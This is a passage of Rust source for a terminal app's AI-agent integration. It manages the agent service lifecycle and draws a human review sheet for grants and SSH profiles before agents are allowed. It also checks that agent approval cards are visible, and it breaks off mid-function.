//! The workspace side of agent tabs (MCP-001 step 3c): service events go to the [`Desk`], its effects become agent
//! tabs opened in the background, and every frame each agent tab is told whether its card is presented (review M2,
//! M9). Built only with the `agents` cargo feature.

use super::*;
use crate::agent_tab_view::{AgentTabEvent, AgentTabView};
use crate::agents_backend::Backend;
use crate::agents_desk::{Desk, Effect, PairKey};
use futures::StreamExt;
use myxterm_agent_service::Event as AgentEvent;
use std::cell::Cell;
use std::rc::Rc;
use std::sync::Arc;

/// Where the toast stack is drawn (see [`Workspace::agent_toast_place`]).
#[derive(Debug, Clone, Copy, PartialEq)]
pub(crate) enum ToastPlace {
    /// Bottom right, as everywhere else.
    Normal,
    /// At the top right, from this height, over the agent tab's log.
    Top(gpui::Pixels),
    /// Not drawn now.
    Held,
}

/// The agent service running in this app (step 3d): one per run. Turning the switch off stops serving and frees the
/// owner lock but keeps the service, so paused clients, counters and repeat state survive (step-3 review M10).
pub(crate) struct Host {
    pub(crate) service: Arc<myxterm_agent_service::Service>,
    profiles: Arc<crate::agents_profiles::ProfilesAdapter>,
    pub(crate) clients: Vec<crate::agents_profiles::ClientRecord>,
    #[cfg(unix)]
    server: Option<myxterm_agent_service::server::Server>,
    pub(crate) socket: Option<std::path::PathBuf>,
    /// Held while serving; freed at switch-off so another window can serve (step-3d review S1).
    lock: Option<myxterm_agent_service::lock::OwnerLock>,
    data: std::path::PathBuf,
}

/// What the start prepared off the UI thread (step-3d review S12).
struct Prepared {
    host: Host,
    events: futures::channel::mpsc::UnboundedReceiver<AgentEvent>,
}

/// Why the service is not running although the switch is on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum NotServing {
    /// Another MyXterm window of this user holds the owner lock.
    Elsewhere,
    /// A file could not be read, the audit log could not be opened, or the endpoint could not be created. Shown in
    /// Settings › AI agents; nothing was overwritten.
    Failed(String),
}

/// The start-up review on screen (step-3 review M6).
pub(crate) struct ReviewSheet {
    pub(crate) review: myxterm_agent_service::Review,
    /// The first frame drawn in an active window: Allow arms the card's delay after it (step-3d review S4).
    shown_at: Option<std::time::Instant>,
    /// The list changed under the human's eyes: say so above the list.
    pub(crate) changed: bool,
    focus: FocusHandle,
    /// The chord is down since its last press: only a fresh press allows (the card's rule).
    chord_down: bool,
    /// The one redraw when Allow arms.
    _arm: Option<gpui::Task<()>>,
}

impl ReviewSheet {
    fn armed(&self) -> bool {
        self.shown_at
            .is_some_and(|t| t.elapsed() >= myxterm_agent_policy::rules::limits::ARMING)
    }
}

/// At quit, the audit records of the cancelled work get this long to reach the disk.
const AUDIT_FLUSH_AT_QUIT: std::time::Duration = std::time::Duration::from_secs(1);

#[derive(Default)]
pub(crate) struct AgentsUi {
    pub(crate) desk: Desk,
    backend: Option<Rc<dyn Backend>>,
    pub(crate) host: Option<Host>,
    pub(crate) not_serving: Option<NotServing>,
    pub(crate) review: Option<ReviewSheet>,
    /// The first-frame start ran (with the switch on at launch).
    started: bool,
    /// The service is being prepared off the UI thread.
    starting: bool,
    /// Open the review when the start finishes.
    start_review: bool,
    /// Give the review sheet the keyboard at its next draw (it opened on the human's action).
    review_focus: bool,
    /// The AI agents page.
    pub(super) page: super::agents_page::PageUi,
    /// Where the toast stack was drawn in the last frame (it moves off the card, and counts as a cover if not).
    pub(crate) toast_bounds: Rc<Cell<Option<gpui::Bounds<gpui::Pixels>>>>,
    /// The toast stack is held back (not drawn) because it would lie on the selected agent card (code review M7).
    pub(crate) toasts_held: bool,
    /// Where the toast stack goes this frame: decided once, in [`Workspace::agents_observe`] (recheck R2).
    pub(crate) toast_place: Option<ToastPlace>,
    /// The toast stack's height as last drawn; kept while it is held back, so the fit check never falls back to a
    /// guess for a stack it has measured (recheck R2).
    pub(crate) toast_height: Rc<Cell<Option<gpui::Pixels>>>,
    /// Debug builds, `MYXTERM_AGENTS_FAKE=show` (or `show-long`, `show-stg`): select the first (or the last) agent
    /// tab once, for screenshots of the card.
    #[cfg(debug_assertions)]
    show_first: bool,
    #[cfg(debug_assertions)]
    show_last: bool,
    _events: Option<gpui::Task<()>>,
}

impl Workspace {
    /// Connects the agent tabs to a backend and its event stream: the service (step 3d) or the fake event source.
    // Called by the debug-build fake until step 3d attaches the service.
    #[cfg_attr(not(any(test, debug_assertions)), allow(dead_code))]
    pub(crate) fn agents_attach(
        &mut self,
        backend: Rc<dyn Backend>,
        mut events: futures::channel::mpsc::UnboundedReceiver<AgentEvent>,
        cx: &mut Context<Self>,
    ) {
        self.agents.backend = Some(backend);
        self.agents._events = Some(cx.spawn(async move |ws, cx| {
            while let Some(e) = events.next().await {
                if ws.update(cx, |ws, cx| ws.agents_event(&e, cx)).is_err() {
                    break;
                }
            }
        }));
    }

    /// Debug builds: `MYXTERM_AGENTS_FAKE=1` drives agent tabs from the fake event source, to check the real
    /// rendered app before the service starts in it. Never in demo, read-only portable, elevated or Windows runs.
    #[cfg(debug_assertions)]
    pub(crate) fn agents_fake_from_env(&mut self, cx: &mut Context<Self>) {
        if std::env::var_os("MYXTERM_AGENTS_FAKE").is_none()
            || !self.agents_enabled
            || crate::agents_ui::Unavailable::here(self.demo).is_some()
        {
            return;
        }
        self.agents.show_first =
            std::env::var_os("MYXTERM_AGENTS_FAKE").is_some_and(|v| v == "show");
        self.agents.show_last =
            std::env::var_os("MYXTERM_AGENTS_FAKE").is_some_and(|v| v == "show-stg");
        let (tx, rx) = futures::channel::mpsc::unbounded();
        let fake = Rc::new(crate::agents_backend::Fake::new(tx));
        let mut demo = crate::agents_backend::demo_events();
        // `show-long`: the long command with marked characters first.
        if std::env::var_os("MYXTERM_AGENTS_FAKE").is_some_and(|v| v == "show-long") {
            demo.swap(0, 1);
            self.agents.show_first = true;
        }
        for e in demo {
            fake.send(e);
        }
        self.agents_attach(fake, rx, cx);
    }

    /// Requests waiting for the human across agent tabs: the plate's count.
    pub(crate) fn agents_waiting(&self) -> usize {
        self.agents.desk.waiting()
    }

    /// What the plate shows now (step 3d). Read on every frame: one service lock, no allocation (step-3d review M4).
    pub(crate) fn agents_facts(&self) -> crate::agents_ui::Facts {
        let host = self.agents.host.as_ref();
        let st = host.map(|h| h.service.status());
        crate::agents_ui::Facts {
            unavailable: crate::agents_ui::Unavailable::here(self.demo),
            elsewhere: self.agents.not_serving == Some(NotServing::Elsewhere),
            failed: matches!(self.agents.not_serving, Some(NotServing::Failed(_))),
            stopped: st.is_some_and(|s| s.stopped || s.stopped_by_user),
            waiting: self.agents_waiting(),
            // A fake event source (debug builds) counts as allowed: nothing real is reachable through it.
            allowed_this_run: st.map_or(self.agents.backend.is_some(), |s| s.allowed),
            needs_attention: st.is_some_and(|s| s.suspended > 0 || s.known_secret_pause),
            all_paused: host
                .zip(st)
                .is_some_and(|(h, s)| !h.clients.is_empty() && s.paused >= h.clients.len()),
        }
    }

    /// Why Settings › AI agents says the agents are not served, if they are not.
    pub(crate) fn agents_not_serving_text(&self) -> Option<String> {
        match &self.agents.not_serving {
            Some(NotServing::Failed(e)) => return Some(e.clone()),
            Some(NotServing::Elsewhere) => {
                return Some(crate::agents_ui::PlateState::Elsewhere.tooltip());
            }
            None => {}
        }
        // Step-3d review S8: the audit log failed, so the service stopped itself.
        self.agents
            .host
            .as_ref()
            .is_some_and(|h| h.service.status().stopped)
            .then(|| {
                tr!("The audit log could not be written, so the agents were stopped. Restart MyXterm to use them again.")
                    .into()
            })
    }

    /// Starts serving agents: at launch after the first frame with the switch on, when the human turns it on, or
    /// when the human asks from the OTHER WINDOW plate. `open_review`: the review sheet then opens by itself (review
    /// M6). The files are read off the UI thread (step-3d review S12). After a stop it serves again behind a new
    /// review.
    pub(crate) fn agents_start(&mut self, open_review: bool, cx: &mut Context<Self>) {
        if !self.agents_enabled || crate::agents_ui::Unavailable::here(self.demo).is_some() {
            return;
        }
        // The debug-build fake is attached instead of a service: never both.
        if self.agents.backend.is_some() && self.agents.host.is_none() {
            return;
        }
        if self.agents.starting {
            self.agents.start_review |= open_review;
            return;
        }
        match self.agents.host.as_mut() {
            None => {
                self.agents.starting = true;
                self.agents.start_review = open_review;
                let prepared = cx.background_spawn(async move { agents_prepare() });
                cx.spawn(async move |ws, cx| {
                    let prepared = prepared.await;
                    let _ = ws.update(cx, |ws, cx| ws.agents_prepared(prepared, cx));
                })
                .detach();
                return;
            }
            Some(h) if h.lock.is_none() => {
                if let Err(why) = agents_reacquire(h) {
                    self.agents.not_serving = Some(why);
                    cx.notify();
                    return;
                }
            }
            Some(_) => {}
        }
        self.agents_serve(open_review, cx);
    }

    fn agents_prepared(&mut self, prepared: Result<Prepared, NotServing>, cx: &mut Context<Self>) {
        self.agents.starting = false;
        let open_review = std::mem::take(&mut self.agents.start_review);
        match prepared {
            Ok(Prepared { mut host, events }) => {
                let backend: Rc<dyn Backend> =
                    Rc::new(crate::agents_backend::ServiceBackend(host.service.clone()));
                // The switch went off while the files were read: keep the service, serve nothing, hold no lock.
                if !self.agents_enabled {
                    host.lock = None;
                }
                self.agents.host = Some(host);
                self.agents_attach(backend, events, cx);
                if self.agents_enabled {
                    self.agents_serve(open_review, cx);
                }
            }
            Err(why) => {
                if self.agents_enabled {
                    self.agents.not_serving = Some(why);
                }
            }
        }
        cx.notify();
    }

    /// Opens the endpoint (if it is not open), checks the pins and, if asked, opens the review.
    fn agents_serve(&mut self, open_review: bool, cx: &mut Context<Self>) {
        let Some(h) = self.agents.host.as_mut() else {
            return;
        };
        #[cfg(unix)]
        if h.server.is_none() {
            // Step-3d review S7: no endpoint means nothing could ever connect; say so instead of a silent plate.
            let Some(socket) = h.socket.clone() else {
                self.agents.not_serving = Some(NotServing::Failed(
                    tr!("This system gives MyXterm no folder for the agents endpoint.").into(),
                ));
                cx.notify();
                return;
            };
            let served = myxterm_sshterm::runtime()
                .map_err(|e| e.to_string())
                .and_then(|rt| {
                    myxterm_agent_service::server::serve(
                        h.service.clone(),
                        socket,
                        rt.handle().clone(),
                    )
                    .map_err(|e| e.to_string())
                });
            match served {
                Ok(server) => h.server = Some(server),
                Err(e) => {
                    self.agents.not_serving = Some(NotServing::Failed(tr!(
                        "The agents endpoint could not be opened: {e}",
                        e = e
                    )));
                    cx.notify();
                    return;
                }
            }
        }
        // Step-3d review M2: serving now, whatever failed before.
        self.agents.not_serving = None;
        self.agents_sync_profiles(cx);
        // Step-3d review S10: the review lists what changed before anything is allowed.
        if let Some(h) = self.agents.host.as_ref() {
            h.service.recheck_pins();
        }
        if open_review {
            self.agents_open_review(cx);
        }
        cx.notify();
    }

    /// The switch went off: every card is withdrawn, every running command cancelled, the endpoint closed (the
    /// socket is removed, bridge connections end) and the owner lock freed. The service object stays for this run
    /// (M10).
    pub(crate) fn agents_stop(&mut self, cx: &mut Context<Self>) {
        if let Some(h) = self.agents.host.as_mut() {
            h.service.stop_all();
            #[cfg(unix)]
            {
                h.server = None;
            }
            h.lock = None;
        }
        self.agents.review = None;
        self.agents.page.draft = None;
        self.agents.not_serving = None;
        cx.notify();
    }

    /// Stop all agents (palette, plate, Agents page): stops serving now; the switch stays on and the plate says
    /// STOPPED until the human allows a new review.
    pub(crate) fn agents_stop_all(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if let Some(h) = self.agents.host.as_ref() {
            h.service.stop_all();
        }
        // Step-3d review S14: the keyboard goes back where it was, not nowhere.
        let draft = self.agents.page.draft.take().is_some();
        if self.agents.review.take().is_some() || draft {
            self.refocus_active(window, cx);
        }
        cx.notify();
    }

    /// At quit (step-3d review S9): cancelled work is recorded and the records reach the disk (bounded), the endpoint
    /// closes and the lock is freed.
    /// A saved session by id, from the store only: never an ssh-config import or a session deleted while its tab is
    /// open (review 3e S12). Every agent path resolves through this.
    pub(super) fn agents_entry(&self, id: &str) -> Option<&myxterm_sessions::Entry> {
        self.store.as_ref()?.get(id)
    }

    pub(super) fn agents_quit(&mut self) {
        if let Some(h) = self.agents.host.as_mut() {
            h.service.stop_all();
            #[cfg(unix)]
            {
                h.server = None;
            }
            // Known limit (step-3d recheck, S9): a running command's own end record can come after this flush; the
            // cancel record before it is written.
            if !h.service.flush_audit(AUDIT_FLUSH_AT_QUIT) {
                eprintln!(
                    "myxterm: the agents audit log was still writing after {AUDIT_FLUSH_AT_QUIT:?} at quit; its end may be missing" // l10n: not-ui stderr log
                );
            }
            h.lock = None;
        }
    }

    /// The switch changed (Settings, or a reset).
    pub(crate) fn agents_switch_changed(&mut self, cx: &mut Context<Self>) {
        if self.agents_enabled {
            self.agents_start(true, cx);
        } else {
            self.agents_stop(cx);
        }
    }

    /// At launch, after the first frame (never before the window is up).
    pub(crate) fn agents_first_frame(&mut self, cx: &mut Context<Self>) {
        if std::mem::replace(&mut self.agents.started, true) {
            return;
        }
        self.agents_start(false, cx);
    }

    /// The plate was clicked: retry after OTHER WINDOW, the review while one is needed, else Settings.
    pub(crate) fn agents_plate_clicked(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if self.agents.not_serving == Some(NotServing::Elsewhere) {
            self.agents_start(true, cx);
            return;
        }
        // While the run needs the human's review (at launch, or after Stop all agents), the plate opens it (step-3
        // review M6). A service stopped by an audit failure needs a restart: Settings says so (step-3d review S8).
        let reviewable = self.agents.host.as_ref().is_some_and(|h| {
            let s = h.service.status();
            !s.allowed && !s.stopped
        }) && self.agents.not_serving.is_none();
        if reviewable {
            self.agents_open_review(cx);
        } else if self.agents.host.is_some() && self.agents.not_serving.is_none() {
            self.open_agents_page(window, cx);
        } else if let Some(d) = (settings_page::SETTINGS.iter()).find(|d| d.id == "agents_enabled")
        {
            // Its row says why nothing is served.
            self.open_settings_at(d, window, cx);
        }
    }

    /// Rebuilds the live profiles the service may ask about: only granted ones (review S8), from the one resolver.
    /// Called when the sessions, the labels or the grants change; never per frame.
    pub(crate) fn agents_sync_profiles(&mut self, _cx: &mut Context<Self>) {
        let Some(h) = self.agents.host.as_ref() else {
            return;
        };
        let granted: std::collections::HashSet<String> = h
            .service
            .grants()
            .list()
            .iter()
            .flat_map(|g| g.profiles.iter().map(|p| p.profile_id.clone()))
            .collect();
        let labels = myxterm_sessions::env_labels::installed();
        let state = myxterm_sessions::LabelState::of(
            &labels,
            myxterm_sessions::env_labels::failed_closed(),
        );
        let user = crate::connect::local_user();
        let mut map = std::collections::HashMap::new();
        for id in granted {
            // One that sync brought is nobody's to use before a person has looked at it (SYNC-001, code review S2).
            if (self.sync_mark(myxterm_sync::item::What::Session, &id)).is_none()
                && let Some(e) = self.agents_entry(&id)
                && self.team_lets_agents(e)
                && let Ok(live) = crate::agents_profiles::live_profile(e, state, user.as_deref())
            {
                map.insert(id, live);
            }
        }
        h.profiles.set(map);
    }

    /// A person has taken a new place for these sessions: what agents still do at the old one ends.
    pub(crate) fn agents_rerouted(&self, ids: &[String]) {
        if let Some(h) = &self.agents.host {
            ids.iter().for_each(|id| h.service.end_profile(id));
        }
    }

    /// Opens the start-up review (from the plate, or right after the switch was turned on).
    pub(crate) fn agents_open_review(&mut self, cx: &mut Context<Self>) {
        let Some(h) = self.agents.host.as_ref() else {
            return;
        };
        if h.service.status().allowed {
            return;
        }
        self.agents.review = Some(ReviewSheet {
            review: h.service.review(),
            shown_at: None,
            changed: false,
            focus: cx.focus_handle(),
            chord_down: false,
            _arm: None,
        });
        self.agents.review_focus = true;
        cx.notify();
    }

    /// "Not now" or Escape on the review sheet.
    pub(crate) fn agents_review_close(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        self.agents.review = None;
        self.refocus_active(window, cx);
        cx.notify();
    }

    /// The start-up review sheet (step-3 review M6, step-3d review M3): what Allow lets out, totals and loose items
    /// first (they never scroll away), then every client and every grant with its pinned destinations.
    pub(super) fn agents_review_box(
        &mut self,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<gpui::AnyElement> {
        use crate::agents_review as rv;
        let sheet = self.agents.review.as_mut()?;
        if std::mem::take(&mut self.agents.review_focus) {
            window.focus(&sheet.focus, cx);
        }
        // Step-3d review S4, S6: the arming delay runs from the first frame the human can see.
        if sheet.shown_at.is_none() && window.is_window_active() {
            sheet.shown_at = Some(std::time::Instant::now());
            sheet._arm = Some(cx.spawn(async move |ws, cx| {
                cx.background_executor()
                    .timer(
                        myxterm_agent_policy::rules::limits::ARMING
                            + std::time::Duration::from_millis(20),
                    )
                    .await;
                let _ = ws.update(cx, |_, cx| cx.notify());
            }));
        }
        let sheet = self.agents.review.as_ref()?;
        let armed = sheet.armed();
        let r = &sheet.review;
        let now = jiff::Timestamp::now();
        let totals = rv::counts(r.grants.list(), &r.suspended, now);
        let names: std::collections::HashMap<&str, &str> = self
            .agents
            .host
            .as_ref()
            .map(|h| {
                h.clients
                    .iter()
                    .map(|c| (c.id.as_str(), c.name.as_str()))
                    .collect()
            })
            .unwrap_or_default();
        let small = |t: String| {
            div()
                .text_size(px(size::UI_SECONDARY))
                .text_color(c(color::TEXT_SECONDARY))
                .child(t)
        };
        let warn = |t: String| {
            div()
                .text_size(px(size::UI_SECONDARY))
                .text_color(c(color::WARN))
                .child(t)
        };
        // The summary: never inside the scrolled list.
        let mut summary = div().flex().flex_col().gap_1();
        if sheet.changed {
            summary = summary.child(
                warn(tr!("The list changed while it was shown: review it again.").into())
                    .debug_selector(|| "agents-review-changed".into()),
            );
        }
        summary = summary.child(
            div()
                .font_weight(FontWeight::SEMIBOLD)
                .debug_selector(|| "agents-review-reach".into())
                .child(tr!(
                    "Agents together can reach: {lab} LAB and {stg} STG profiles.",
                    lab = totals.lab,
                    stg = totals.stg
                )),
        );
        let loose: [(usize, String); 7] = [
            (
                totals.addresses,
                trn!(
                    n = totals.addresses,
                    one = "{n} grant shows host addresses to agents.",
                    other = "{n} grants show host addresses to agents."
                ),
            ),
            (
                totals.saved_password,
                trn!(
                    n = totals.saved_password,
                    one = "{n} profile may sign in with a saved password.",
                    other = "{n} profiles may sign in with a saved password."
                ),
            ),
            (
                totals.password_port,
                trn!(
                    n = totals.password_port,
                    one = "{n} profile may send its saved password to a port other than 22.",
                    other = "{n} profiles may send their saved password to a port other than 22."
                ),
            ),
            (
                totals.proxy,
                trn!(
                    n = totals.proxy,
                    one = "{n} profile connects through a proxy or a proxy command.",
                    other = "{n} profiles connect through a proxy or a proxy command."
                ),
            ),
            (
                totals.legacy,
                trn!(
                    n = totals.legacy,
                    one = "{n} profile allows legacy algorithms.",
                    other = "{n} profiles allow legacy algorithms."
                ),
            ),
            (
                totals.suspended,
                trn!(
                    n = totals.suspended,
                    one = "{n} grant is suspended: its profile changed since it was granted.",
                    other =
                        "{n} grants are suspended: their profiles changed since they were granted."
                ),
            ),
            (
                totals.expired,
                trn!(
                    n = totals.expired,
                    one = "{n} grant has expired and reaches nothing.",
                    other = "{n} grants have expired and reach nothing."
                ),
            ),
        ];
        for (n, text) in loose {
            if n > 0 {
                summary = summary.child(warn(text));
            }
        }
        // The list.
        let mut body = div().flex().flex_col().gap_2();
        body = body.child(div().font_weight(FontWeight::SEMIBOLD).child(trn!(
            n = r.clients.len(),
            one = "{n} paired client",
            other = "{n} paired clients"
        )));
        for id in &r.clients {
            // The id first: a name can't pose as the id drawn after it.
            let name = names.get(id.as_str()).copied().unwrap_or_default();
            body = body.child(small(format!(
                "{id}  ·  {}",
                myxterm_agent_policy::text::sanitise_line(name, 64)
            )));
        }
        body = body.child(div().pt_2().font_weight(FontWeight::SEMIBOLD).child(trn!(
            n = r.grants.list().len(),
            one = "{n} grant",
            other = "{n} grants"
        )));
        for g in r.grants.list() {
            let expired = g.is_expired(now);
            let mut head = div().flex().gap_2().items_center().child(small(tr!(
                "{client}, until {until}",
                client = g.client,
                until = rv::when(&g.expires)
            )));
            if expired {
                head = head.child(warn(tr!(ctx = "agents review", "expired").into()));
            }
            if g.show_addresses {
                head = head.child(warn(tr!(ctx = "agents review", "addresses shown").into()));
            }
            body = body.child(head);
            for p in &g.profiles {
                let mut line = format!("{}@{}:{}", p.target.user, p.target.host, p.target.port);
                if !p.jumps.is_empty() {
                    let via: Vec<String> = p
                        .jumps
                        .iter()
                        .map(|j| format!("{}@{}:{}", j.user, j.host, j.port))
                        .collect();
                    line = format!(
                        "{line}  ·  {}",
                        tr!(ctx = "identity strip", "via {jump}", jump = via.join(", "))
                    );
                }
                let l = rv::loose(p);
                let mut tags: Vec<String> = Vec::new();
                if rv::is_suspended(&r.suspended, &g.id, &p.profile_id) {
                    tags.push(tr!(ctx = "agents review", "suspended").into());
                }
                if l.saved_password {
                    tags.push(tr!(ctx = "agents review", "saved password").into());
                }
                if let Some(port) = l.password_port {
                    tags.push(tr!(
                        ctx = "agents review",
                        "password to port {port}",
                        port = port
                    ));
                }
                if let Some(route) = rv::proxy_text(p) {
                    tags.push(format!(
                        "{} {}",
                        tr!(ctx = "agents review", "proxy"),
                        myxterm_agent_policy::text::sanitise_line(&route, 120)
                    ));
                }
                if l.legacy {
                    tags.push(tr!(ctx = "agents review", "legacy algorithms").into());
                }
                body = body.child(
                    div()
                        .pl_3()
                        .flex()
                        .flex_col()
                        .child(
                            div()
                                .flex()
                                .gap_2()
                                .items_center()
                                .child(plate(p.class.clone(), class_colour(p.class()), true))
                                .child(
                                    div().font_weight(FontWeight::MEDIUM).child(
                                        myxterm_agent_policy::text::sanitise_line(&p.name, 80),
                                    ),
                                )
                                .children((!tags.is_empty()).then(|| warn(tags.join(" · ")))),
                        )
                        .child(
                            div()
                                .pl_1()
                                .font_family(theme::MONO_FONT)
                                .text_size(px(size::UI_SECONDARY))
                                .text_color(c(color::TEXT_SECONDARY))
                                .child(myxterm_agent_policy::text::sanitise_line(&line, 300)),
                        )
                        // Fable 3d-2 Q8: the grants file is writable by the agent, so its notes are shown here
                        // in full, and the review's digest covers them.
                        .when(!p.notes.is_empty(), |d| {
                            d.child(
                                div()
                                    .pl_1()
                                    .text_size(px(size::UI_SECONDARY))
                                    .child(
                                        tr!(ctx = "agents review", "Notes for agents:").to_string(),
                                    )
                                    .children(
                                        myxterm_agent_policy::text::sanitise_notes(
                                            &p.notes,
                                            myxterm_agent_policy::grants::MAX_AGENT_NOTES,
                                        )
                                        .lines()
                                        .map(|l| div().pl_2().child(l.to_string()))
                                        .collect::<Vec<_>>(),
                                    ),
                            )
                        }),
                );
            }
        }
        let allow = Workspace::button_kind(
            "agents-review-allow",
            "check",
            tr!(button, ctx = "agents review", "Allow for this run"),
            ButtonKind::Primary,
        )
        .debug_selector(|| "agents-review-allow".into())
        .tooltip(crate::files_panel::tip(
            tr!("Allow for this run").to_string(),
            crate::platform::keys(&["⌘", "↩"], &["Ctrl", "↩"]), // l10n: not-ui key cap
        ))
        .when(!armed, |b| b.opacity(0.45).cursor_default())
        .when(armed, |b| {
            b.on_click(cx.listener(|ws, ev: &gpui::ClickEvent, _, cx| {
                // The card's rule: one aimed mouse click, never a keyboard click or a double click.
                if matches!(ev, gpui::ClickEvent::Mouse(m) if m.up.click_count == 1 && !m.down.first_mouse) {
                    ws.agents_allow(cx);
                }
            }))
        });
        let not_now = Workspace::button_kind(
            "agents-review-not-now",
            "",
            tr!(button, ctx = "agents review", "Not now"),
            ButtonKind::Secondary,
        )
        .debug_selector(|| "agents-review-not-now".into())
        .on_click(cx.listener(|ws, _, window, cx| ws.agents_review_close(window, cx)));
        let focus = sheet.focus.clone();
        Some(
            div()
                .absolute()
                .inset_0()
                .flex()
                .items_center()
                .justify_center()
                .bg(theme::scrim())
                .occlude()
                .child(
                    div()
                        .debug_selector(|| "agents-review".into())
                        .track_focus(&focus)
                        .on_key_down(cx.listener(|ws, ev: &KeyDownEvent, window, cx| {
                            // Escape is Not now. Enter and Space never allow; the card's chord does, once armed, on a
                            // fresh press only (step-3d review S3).
                            if ev.keystroke.key == "escape" {
                                ws.agents_review_close(window, cx);
                                cx.stop_propagation();
                                return;
                            }
                            let m = &ev.keystroke.modifiers;
                            let act = crate::agents_card::key_act(
                                &ev.keystroke.key,
                                m.platform,
                                m.control,
                                m.shift,
                                m.alt,
                            );
                            if act != crate::agents_card::KeyAct::Approve {
                                return;
                            }
                            cx.stop_propagation();
                            let Some(sheet) = ws.agents.review.as_mut() else {
                                return;
                            };
                            if ev.is_held || std::mem::replace(&mut sheet.chord_down, true) {
                                return;
                            }
                            ws.agents_allow(cx);
                        }))
                        // The latch clears only when the chord's modifier goes up (step-3d recheck R3).
                        .on_modifiers_changed(cx.listener(
                            |ws, ev: &gpui::ModifiersChangedEvent, _, _| {
                                let m = &ev.modifiers;
                                let held = if cfg!(target_os = "macos") {
                                    m.platform
                                } else {
                                    m.control
                                };
                                if !held && let Some(sheet) = ws.agents.review.as_mut() {
                                    sheet.chord_down = false;
                                }
                            },
                        ))
                        .w(px(680.0))
                        .max_w(gpui::relative(0.92))
                        .max_h(gpui::relative(0.85))
                        .flex()
                        .flex_col()
                        .gap_3()
                        .p_5()
                        .rounded(px(size::R_LG))
                        .bg(c(color::RAISED))
                        .border_1()
                        .border_color(c(color::BORDER))
                        .shadow(theme::elevation(3))
                        .child(
                            div()
                                .text_size(px(16.0))
                                .font_weight(FontWeight::SEMIBOLD)
                                .child(tr!("Allow AI agents for this run of MyXterm?")),
                        )
                        .child(small(tr!("Until you allow it, agents get no answer but \"review needed\". Every command still needs your approval on its card.").into()))
                        .child(summary)
                        .child(
                            crate::page_scroll::block("agents-review-list-bar", div().flex_1().min_h_0().flex().flex_col(), div()
                                .id("agents-review-list")
                                .flex_1()
                                .min_h_0()
                                .overflow_y_scroll()
                                .border_t_1()
                                .border_color(c(color::BORDER))
                                .pt_2()
                                .child(body)),
                        )
                        .child(
                            div()
                                .flex()
                                .gap_2()
                                .justify_end()
                                .child(not_now)
                                .child(allow),
                        ),
                )
                .into_any_element(),
        )
    }

    /// Allow for this run, on the review the human saw, once armed. Refused when the list changed meanwhile: the
    /// sheet then shows the new list, says so, and arms again (step-3 review M6, N5; step-3d review S6).
    pub(crate) fn agents_allow(&mut self, cx: &mut Context<Self>) {
        let (Some(h), Some(sheet)) = (self.agents.host.as_ref(), self.agents.review.as_mut())
        else {
            return;
        };
        if !sheet.armed() {
            return;
        }
        match h.service.allow_this_run(&sheet.review.digest) {
            Ok(()) => self.agents.review = None,
            Err(myxterm_agent_service::ReviewChanged) => {
                sheet.review = h.service.review();
                sheet.shown_at = None;
                sheet._arm = None;
                sheet.changed = true;
            }
        }
        cx.notify();
    }

    // Called by the debug-build fake until step 3d attaches the service.
    #[cfg_attr(not(any(test, debug_assertions)), allow(dead_code))]
    fn agents_event(&mut self, e: &AgentEvent, cx: &mut Context<Self>) {
        // The page reads the grants again at its next draw (suspensions, pauses).
        self.agents.page.grants = None;

        let fx = self.agents.desk.apply(e);
        self.agents_effects(fx, cx);
        cx.notify();
    }

    fn agent_view(&self, key: &PairKey, cx: &App) -> Option<Entity<AgentTabView>> {
        self.tabs.iter().find_map(|t| match t {
            Tab::Agent(v) if v.read(cx).key() == key => Some(v.clone()),
            _ => None,
        })
    }

    fn agents_effects(&mut self, fx: Vec<Effect>, cx: &mut Context<Self>) {
        let Some(backend) = self.agents.backend.clone() else {
            return;
        };
        for e in fx {
            match e {
                Effect::Open(key) => {
                    let Some(tab) = self.agents.desk.tab(&key).cloned() else {
                        continue;
                    };
                    let view = cx.new(|cx| AgentTabView::new(tab, backend.clone(), cx));
                    let sub = cx.subscribe(&view, |ws, view, ev: &AgentTabEvent, cx| {
                        let key = view.read(cx).key().clone();
                        match ev {
                            AgentTabEvent::Decided {
                                request_id,
                                approved,
                            } => ws.agents.desk.decided(request_id, *approved),
                            AgentTabEvent::ShowNext => {
                                let fx = ws.agents.desk.show_next(&key);
                                ws.agents_effects(fx, cx);
                            }
                        }
                        cx.notify();
                    });
                    self._subs.push(sub);
                    // M9: appended at the end, in the background. `active`, the recency list, the index shortcuts
                    // and the keyboard stay where they are.
                    // Issue #342: agent tabs live in the main window.
                    self.push_tab(MAIN_STRIP, Tab::Agent(view));
                }
                Effect::Changed(key) => {
                    if let (Some(view), Some(tab)) = (
                        self.agent_view(&key, cx),
                        self.agents.desk.tab(&key).cloned(),
                    ) {
                        view.update(cx, |v, cx| v.set_tab(tab, cx));
                    }
                }
            }
        }
    }

    /// The human closed an agent tab: its requests keep waiting, and a free slot goes to a waiting pair.
    pub(super) fn agents_tab_closed(&mut self, gone: &Tab, cx: &mut Context<Self>) {
        if let Tab::Agent(v) = gone {
            let key = v.read(cx).key().clone();
            let fx = self.agents.desk.close(&key);
            self.agents_effects(fx, cx);
        }
    }

    /// Every frame: whether each agent card is presented (M2). `overlay` is set when a sheet, menu, palette or the
    /// peeking command bar is drawn over the tab content this frame; those count as covering the whole window. The
    /// toast stack counts by where it was drawn.
    pub(super) fn agents_observe(
        &mut self,
        overlay: bool,
        window: &Window,
        cx: &mut Context<Self>,
    ) {
        let viewport = gpui::Bounds::new(gpui::point(px(0.0), px(0.0)), window.viewport_size());
        let mut covers = Vec::new();
        // A drag in progress draws its preview over anything (code review S3).
        if overlay || cx.has_active_drag() {
            covers.push(viewport);
        }
        // M7: toasts that would lie on the card are held back; the update toast's clock waits meanwhile. The place is
        // decided here once per frame; the stack drawn later in this frame uses it (recheck R2).
        let place = self.agent_toast_place(cx);
        self.agents.toast_place = Some(place);
        let held = !self.toasts.is_empty() && place == ToastPlace::Held;
        if held != self.agents.toasts_held {
            self.agents.toasts_held = held;
            self.update_toast_clock(cx);
        }
        if self.toasts.is_empty() {
            self.agents.toast_height.set(None);
        }
        if self.toasts.is_empty() || held {
            self.agents.toast_bounds.set(None);
        } else if let Some(b) = self.agents.toast_bounds.get() {
            covers.push(b);
        }
        #[cfg(debug_assertions)]
        if (self.agents.show_first || self.agents.show_last)
            && let Some(i) = if self.agents.show_last {
                self.tabs.iter().rposition(|t| matches!(t, Tab::Agent(_)))
            } else {
